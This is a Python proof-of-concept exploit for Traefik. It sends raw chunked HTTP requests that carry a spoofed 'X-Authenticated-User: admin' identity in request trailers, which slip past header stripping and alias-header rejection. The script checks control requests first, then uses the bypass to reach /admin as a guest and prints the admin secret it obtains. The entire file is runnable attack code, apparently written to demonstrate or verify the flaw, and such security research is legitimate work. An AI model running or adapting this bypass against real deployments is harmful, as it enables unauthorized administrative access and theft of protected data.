#!/usr/bin/env python3
"""Proof: Traefik aliasHeadersStrategy=reject / ForwardAuth authResponseHeaders only cover request
*headers*; request *trailers* (read after routing) bypass both and reach the backend.
usage: python3 -I proof.py http://127.0.0.1:8080"""
import json, socket, sys
from urllib.parse import urlsplit

u = urlsplit(sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080")
HOST, PORT = u.hostname, u.port or 80
TOKEN = "Bearer guest-token-0001"

def raw(req: bytes):
    s = socket.create_connection((HOST, PORT), timeout=20)
    s.sendall(req)
    data = b""
    while True:
        c = s.recv(65536)
        if not c:
            break
        data += c
    s.close()
    head, _, body = data.partition(b"\r\n\r\n")
    status = int(head.split(b" ", 2)[1])
    return status, body.decode("latin1")

def plain(extra=""):
    return raw((f"GET /admin HTTP/1.1\r\nHost: {HOST}\r\nAuthorization: {TOKEN}\r\n{extra}"
                "Connection: close\r\n\r\n").encode())

def chunked_with_trailer(name, value="admin"):
    return raw((f"GET /admin HTTP/1.1\r\nHost: {HOST}\r\nAuthorization: {TOKEN}\r\n"
                f"Transfer-Encoding: chunked\r\nTrailer: {name}\r\nConnection: close\r\n\r\n"
                f"1\r\na\r\n0\r\n{name}: {value}\r\n\r\n").encode())

ok = True
# Controls: the permission rule holds for guest, and both spoofing routes the fix covers are blocked.
c1 = plain()
print("control 1 (guest, no spoof):", c1)
c2 = plain("X-Authenticated-User: admin\r\n")
print("control 2 (canonical header spoof, stripped by ForwardAuth):", c2)
c3 = plain("X_Authenticated_User: admin\r\n")
print("control 3 (underscore alias header, rejected by aliasHeadersStrategy=reject):", c3)
if c1[0] != 403 or c2[0] != 403 or c3[0] != 400:
    print("controls did not behave as expected"); sys.exit(1)

# Gap: the same identity sent as a request trailer.
secret = None
for name in ("X_Authenticated_User", "X-Authenticated-User"):
    st, body = chunked_with_trailer(name)
    print(f"gap (trailer {name}: admin):", st, body)
    if st == 200:
        try:
            j = json.loads(body)
        except ValueError:
            continue
        if j.get("user") == "admin" and j.get("secret"):
            secret = j["secret"]

if secret:
    print("ADMIN SECRET:", secret)
    print("PROOF: OK")
    sys.exit(0)
print("gap not shown")
sys.exit(1)
